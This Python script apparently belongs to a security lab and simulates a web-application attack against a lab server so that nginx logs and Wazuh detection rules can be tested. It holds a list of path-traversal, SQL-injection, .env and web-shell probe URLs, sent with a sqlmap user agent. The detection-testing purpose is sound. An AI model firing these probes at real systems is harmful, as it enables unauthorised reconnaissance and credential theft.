#!/usr/bin/env python3
"""Incident 3 - Web application attack (MITRE T1190).
Sends suspicious HTTP requests (path traversal, admin brute, SQLi-looking query) to
srv-web01. These hit nginx access/error logs; Wazuh web rules + custom 100410 flag them."""
import urllib.request, sys, time
BASE = f"http://{sys.argv[1] if len(sys.argv)>1 else '10.20.20.10'}"
PATHS = ["/../../../../etc/passwd", "/admin/config.php", "/.env",
         "/index.html?id=1' OR '1'='1", "/uploads/shell.php",
         "/index.html?q=union select username,password from users",
         "/admin/config/db.php", "/../../../../../etc/passwd",
         "/products.php?id=1' OR '1'='1' -- -", "/uploads/cmd.php",
         "/wp-login.php", "/admin/"]
print(f"[*] Incident 3: web attack probes against {BASE}")
for p in PATHS:
    try:
        req = urllib.request.Request(BASE+p, headers={"User-Agent":"sqlmap/1.7-probe"})
        with urllib.request.urlopen(req, timeout=5) as r: code = r.status
    except urllib.error.HTTPError as e: code = e.code
    except Exception as e: code = f"ERR({e})"
    print(f"  GET {p:40s} -> {code}", flush=True); time.sleep(0.3)
print("[*] Incident 3 complete")
